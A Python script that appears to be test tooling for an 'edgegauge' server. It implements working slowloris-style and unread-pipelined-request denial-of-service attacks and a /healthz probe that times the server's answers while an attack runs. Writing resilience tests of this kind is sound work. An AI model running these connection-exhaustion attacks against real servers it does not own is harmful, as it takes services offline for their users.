"""What one device of the tailnet could do to an edgegauge of your own, for its tests.

python3 -I attack.py HOST PORT [--source IP] [--hold SECONDS] half COUNT
    keeps COUNT connections that each sent half a request, opening again those that were closed.
    Prints "holding" once they are open and, at the end, how many it holds: "held=N of COUNT".
python3 -I attack.py HOST PORT [...] unread CONNECTIONS REQUESTS PATH
    asks REQUESTS times for PATH on each connection and never reads an answer.
python3 -I attack.py HOST PORT [...] probe
    the owner's page: one GET /healthz, "200 in N ms", or exit status 1.
"""

import argparse
import resource
import select
import socket
import sys
import time

# As small as the kernel allows: what the attacker does not take stays in the server's memory.
SMALL_RECEIVE_BUFFER = 4096
# Shorter than any attack of the tests holds: an answer that waits for the attacker to leave fails.
PROBE_TIMEOUT_S = 2.0


def connect(target: argparse.Namespace, receive_buffer: int | None = None) -> socket.socket:
    family = socket.AF_INET6 if ":" in target.host else socket.AF_INET
    opened = socket.socket(family, socket.SOCK_STREAM)
    if receive_buffer:
        opened.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, receive_buffer)
    if target.source:
        opened.bind((target.source, 0))
    opened.settimeout(PROBE_TIMEOUT_S)
    opened.connect((target.host, target.port))
    return opened


def request(target: argparse.Namespace, path: str) -> bytes:
    host = f"[{target.host}]" if ":" in target.host else target.host
    return f"GET {path} HTTP/1.1\r\nHost: {host}\r\n".encode()


def is_closed(opened: socket.socket) -> bool:
    # Not select(), which cannot watch a descriptor above 1023.
    watched = select.poll()
    watched.register(opened, select.POLLIN)
    try:
        return bool(watched.poll(0)) and opened.recv(1, socket.MSG_PEEK) == b""
    except OSError:
        return True


def half_sent(target: argparse.Namespace) -> socket.socket | None:
    try:
        opened = connect(target)
        opened.sendall(request(target, "/healthz"))
        return opened
    except OSError:
        return None


def half(target: argparse.Namespace) -> int:
    held = [half_sent(target) for _ in range(target.count)]
    print("holding", flush=True)
    end = time.monotonic() + target.hold
    while time.monotonic() < end:
        time.sleep(0.2)
        held = [s if s and not is_closed(s) else half_sent(target) for s in held]
    # Time for the server to have closed what it is not going to keep.
    time.sleep(0.2)
    print(f"held={sum(1 for s in held if s and not is_closed(s))} of {target.count}", flush=True)
    return 0


def unread(target: argparse.Namespace) -> int:
    asked = (request(target, target.path) + b"\r\n") * target.requests
    held = []
    for _ in range(target.connections):
        try:
            opened = connect(target, SMALL_RECEIVE_BUFFER)
            opened.sendall(asked)
            held.append(opened)
        except OSError:
            continue
    print("holding", flush=True)
    time.sleep(target.hold)
    print(f"asked on {len(held)} of {target.connections}", flush=True)
    return 0


def probe(target: argparse.Namespace) -> int:
    started = time.monotonic()
    try:
        with connect(target) as opened:
            opened.sendall(request(target, "/healthz") + b"Connection: close\r\n\r\n")
            answer = opened.recv(64)
    except OSError as error:
        print(f"no answer: {error}")
        return 1
    status = answer.split(b" ", 2)[1:2]
    print(f"{b''.join(status).decode()} in {(time.monotonic() - started) * 1000:.0f} ms")
    return 0 if status == [b"200"] else 1


def arguments(words: list[str]) -> argparse.Namespace:
    parser = argparse.ArgumentParser()
    parser.add_argument("host")
    parser.add_argument("port", type=int)
    parser.add_argument("--source", help="the local address to come from")
    parser.add_argument("--hold", type=float, default=1.0)
    modes = parser.add_subparsers(required=True)
    halves = modes.add_parser("half")
    halves.add_argument("count", type=int)
    halves.set_defaults(run=half)
    readers = modes.add_parser("unread")
    readers.add_argument("connections", type=int)
    readers.add_argument("requests", type=int)
    readers.add_argument("path")
    readers.set_defaults(run=unread)
    modes.add_parser("probe").set_defaults(run=probe)
    return parser.parse_args(words)


def main(words: list[str]) -> int:
    hard = resource.getrlimit(resource.RLIMIT_NOFILE)[1]
    resource.setrlimit(resource.RLIMIT_NOFILE, (hard, hard))
    target = arguments(words)
    return target.run(target)


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
